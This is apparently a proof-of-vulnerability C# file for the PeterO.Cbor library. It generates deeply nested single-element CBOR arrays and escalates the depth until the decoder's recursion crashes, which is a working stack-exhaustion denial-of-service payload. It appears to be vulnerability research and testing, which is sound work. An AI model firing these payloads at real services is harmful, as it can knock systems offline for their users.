// PoV — PeterO.Cbor, nested CBOR array. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// CBORObject array composite and its triggered decode traversal. A CBOR array-of-one header (0x81)
// repeated n times around a 0 integer (0x00); CBORObject.DecodeFromBytes parses the item tree and
// recurses once per level. (Same nested-array payload family as the mvn/pypi/npm CBOR instances.)
using Ttt.PovRunner;
using PeterO.Cbor;

// n nested single-element arrays (major type 4, count 1 => 0x81) around a 0 integer (0x00).
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var b = new byte[n + 1];
    for (var i = 0; i < n; i++) b[i] = 0x81;
    b[n] = 0x00;
    return b;
}

static void Consume(byte[] data)
{
    // Decodes the CBOR item tree, descending once per nested array.
    CBORObject.DecodeFromBytes(data);
}

return BoundedRunner.Run(args, Generate, Consume, "nested-array-{0}.cbor");
